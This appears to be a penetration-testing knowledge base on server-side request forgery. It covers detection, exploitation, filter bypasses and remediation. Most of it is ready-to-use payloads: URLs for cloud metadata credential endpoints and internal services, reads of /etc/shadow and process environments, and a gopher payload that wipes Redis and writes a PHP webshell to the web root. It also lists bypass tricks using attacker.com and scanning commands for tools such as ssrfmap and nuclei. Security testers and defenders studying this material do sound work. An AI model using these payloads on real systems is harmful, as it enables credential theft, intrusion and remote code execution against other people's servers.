# Server-Side Request Forgery (SSRF) Attack Knowledge Base

## Overview

Server-Side Request Forgery (SSRF) is a vulnerability that allows an attacker to induce the server-side application to make HTTP requests to an arbitrary domain or internal resource of the attacker's choosing. The server acts as a proxy, enabling access to internal services, cloud metadata endpoints, and other resources not directly reachable from the outside.

- **OWASP Classification**: A10:2021 - Server-Side Request Forgery
- **Common Targets**: URL fetch features, PDF generators, image processors, webhook configurations, URL previews, import/export functions
- **Severity**: High to Critical (CVSS 7.5-9.8)
- **Impact**: Internal network scanning, access to cloud metadata (credentials), reading internal files, remote code execution via internal services

## Detection Methods

### Manual Testing

1. **External callback**: Replace URL parameter with attacker-controlled server and check for incoming request
2. **Localhost access**: Try fetching `http://127.0.0.1` or `http://localhost` and observe response
3. **Internal IP scanning**: Try `http://192.168.1.1`, `http://10.0.0.1`, `http://172.16.0.1`
4. **Cloud metadata**: Try `http://169.254.169.254/latest/meta-data/` (AWS) and check response
5. **Protocol schemes**: Try `file:///etc/passwd`, `dict://`, `gopher://`

### Common Injection Points

- URL parameters: `url=`, `uri=`, `path=`, `src=`, `dest=`, `redirect=`, `link=`, `fetch=`, `site=`, `html=`, `val=`, `img=`
- Webhook URLs, callback URLs
- File import from URL features
- PDF/image generation from URL

### Automated Detection

```bash
# SSRFmap
python3 ssrfmap.py -r request.txt -p url -m readfiles

# Using Burp Collaborator / interactsh for blind SSRF
interactsh-client

# Nuclei SSRF templates
nuclei -u "http://target.com" -t ssrf/ -silent

# ffuf for parameter discovery
ffuf -u "http://target.com/fetch?FUZZ=http://attacker.com" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs 0
```

### Judgment Criteria

- Server fetches content from attacker-controlled URL
- Response contains internal service data or error messages
- Cloud metadata information returned
- Different responses for internal vs external URLs
- DNS resolution from target server observed

## Exploitation Techniques

### Basic SSRF Payloads

```
# Localhost access
http://127.0.0.1
http://localhost
http://127.0.0.1:80
http://127.0.0.1:8080
http://127.0.0.1:443
http://127.0.0.1:8443
http://127.0.0.1:3000
http://0.0.0.0
http://[::1]
http://0177.0.0.1        # Octal
http://2130706433         # Decimal
http://0x7f.0x0.0x0.0x1  # Hex
```

### Cloud Metadata Endpoints

```
# AWS EC2 Metadata (IMDSv1)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE-NAME]
http://169.254.169.254/latest/user-data

# AWS EC2 Metadata (IMDSv2 - requires token)
# Step 1: Get token (may not work via SSRF unless you control headers)
# PUT http://169.254.169.254/latest/api/token with header X-aws-ec2-metadata-token-ttl-seconds: 21600

# GCP Metadata
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
# Requires header: Metadata-Flavor: Google

# Azure Metadata
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Requires header: Metadata: true

# DigitalOcean
http://169.254.169.254/metadata/v1/

# Alibaba Cloud
http://100.100.100.200/latest/meta-data/
```

### Internal Service Discovery

```
# Common internal services
http://127.0.0.1:6379/       # Redis
http://127.0.0.1:11211/      # Memcached
http://127.0.0.1:27017/      # MongoDB
http://127.0.0.1:9200/       # Elasticsearch
http://127.0.0.1:5601/       # Kibana
http://127.0.0.1:8500/       # Consul
http://127.0.0.1:2379/       # etcd
http://127.0.0.1:9090/       # Prometheus
http://127.0.0.1:3000/       # Grafana
http://127.0.0.1:15672/      # RabbitMQ Management
http://127.0.0.1:8080/       # Various admin panels
http://127.0.0.1:9000/       # Various services
http://127.0.0.1:4848/       # GlassFish
http://127.0.0.1:8888/       # Jupyter Notebook
```

### Protocol Smuggling

```
# File protocol
file:///etc/passwd
file:///etc/shadow
file:///proc/self/environ
file:///proc/self/cmdline
file:///proc/net/tcp
file:///C:/Windows/win.ini       # Windows

# Gopher protocol (powerful for interacting with internal services)
# Redis: flush all and write webshell
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$34%0d%0a%0a%0a<%3Fphp%20system(%24_GET['c'])%3B%3F>%0a%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$13%0d%0a/var/www/html%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$9%0d%0ashell.php%0d%0a*1%0d%0a$4%0d%0asave%0d%0a

# Dict protocol
dict://127.0.0.1:6379/INFO

# TFTP protocol
tftp://attacker.com/file
```

### Filter/Bypass Techniques

```
# URL encoding
http://127.0.0.1 -> http://%31%32%37%2e%30%2e%30%2e%31

# Double URL encoding
http://127.0.0.1 -> http://%25%33%31%25%33%32%25%33%37%2e%30%2e%30%2e%31

# Alternative IP representations
127.0.0.1 -> 2130706433      (decimal)
127.0.0.1 -> 0x7f000001      (hex)
127.0.0.1 -> 0177.0.0.1      (octal)
127.0.0.1 -> 127.1            (short form)
127.0.0.1 -> 127.0.1          (short form)
127.0.0.1 -> 0                (Linux: 0 resolves to 127.0.0.1)

# DNS rebinding
# Register a domain that alternates between attacker IP and 127.0.0.1
# Tools: rbndr.us, 1u.ms

# Redirect-based bypass
# Host a redirect at attacker.com that redirects to 127.0.0.1
http://attacker.com/redirect?url=http://127.0.0.1

# Using @
http://attacker.com@127.0.0.1
http://127.0.0.1#@attacker.com

# Using enclosed alphanumerics
http://①②⑦.⓪.⓪.①

# IPv6 representations
http://[::ffff:127.0.0.1]
http://[0:0:0:0:0:ffff:127.0.0.1]
http://[::1]

# Rare URL schemes
jar:http://attacker.com/evil.jar!/file.txt

# URL parser confusion
http://127.0.0.1\@attacker.com
http://attacker.com\@127.0.0.1

# Subdomain-based (use a DNS service or register subdomain)
# 127.0.0.1.nip.io resolves to 127.0.0.1
http://127.0.0.1.nip.io/
http://a.127.0.0.1.1u.ms/
```

### Blind SSRF Exploitation

```bash
# Use interactsh or Burp Collaborator for detection
# Replace URL with callback domain
url=http://CALLBACK_DOMAIN

# If blind, try:
# 1. Time-based: internal ports that hang vs close immediately
# 2. Error-based: different error messages for open vs closed ports
# 3. DNS-based: observe DNS resolution at callback server
```

## Verification Methods

1. **Callback confirmation**: Receive HTTP request at attacker-controlled server
2. **Data extraction**: Successfully read cloud metadata or internal files
3. **Port scanning**: Map internal network by observing response differences
4. **Demonstrate impact**: Show credential extraction from metadata or internal service access
5. **Evidence collection**:
   - HTTP request with SSRF payload
   - HTTP response showing internal data
   - Callback server logs
   - Cloud metadata contents

## Remediation Suggestions

### Quick Mitigations
- Implement URL allowlists for outbound requests
- Block requests to private/internal IP ranges (RFC 1918)
- Block requests to link-local addresses (169.254.x.x)
- Disable unnecessary URL schemes (file://, gopher://, dict://)
- Deploy WAF rules to detect SSRF patterns

### Root Cause Fixes
- Validate and sanitize all user-supplied URLs
- Use allowlists for permitted domains and IP ranges
- Implement network segmentation between application and internal services
- Enforce IMDSv2 for AWS instances (requires token header)
- Use a dedicated HTTP client that resolves DNS and validates the IP before connecting
- Disable HTTP redirects in server-side URL fetching or re-validate after redirect
- Run URL-fetching services in isolated network segments with no access to internal resources
